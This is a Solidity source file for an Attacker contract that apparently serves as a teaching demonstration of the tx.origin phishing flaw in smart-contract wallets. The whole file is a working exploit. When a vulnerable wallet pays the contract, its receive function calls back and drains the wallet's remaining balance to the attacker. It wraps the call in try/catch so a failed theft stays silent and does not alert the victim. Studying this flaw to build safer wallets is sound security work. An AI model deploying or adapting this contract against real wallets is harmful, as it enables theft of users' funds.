// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWallet {
    function transferTo(address payable dest, uint256 amount) external;
}

/**
 * @title Attacker
 * @notice Demonstration only, for use against the wallets in this repo on a
 *         local test network.
 *
 * The attack needs the wallet owner to send ETH here (for example, an attacker
 * poses as a seller or a payee and gets paid). When the payment arrives,
 * `receive` calls back into the paying wallet and asks it to send its whole
 * remaining balance to the attacker. Because the owner started the
 * transaction, `tx.origin` is still the owner, so a wallet that checks
 * `tx.origin` approves it.
 */
contract Attacker {
    address payable public immutable attacker;

    constructor() {
        attacker = payable(msg.sender);
    }

    receive() external payable {
        IWallet wallet = IWallet(msg.sender);
        uint256 remaining = msg.sender.balance;
        if (remaining == 0) return;

        // try/catch so the original payment still succeeds when the wallet is
        // safe. A real attacker would not want a failed theft to block the
        // payment and tip off the victim.
        try wallet.transferTo(attacker, remaining) {} catch {}
    }
}
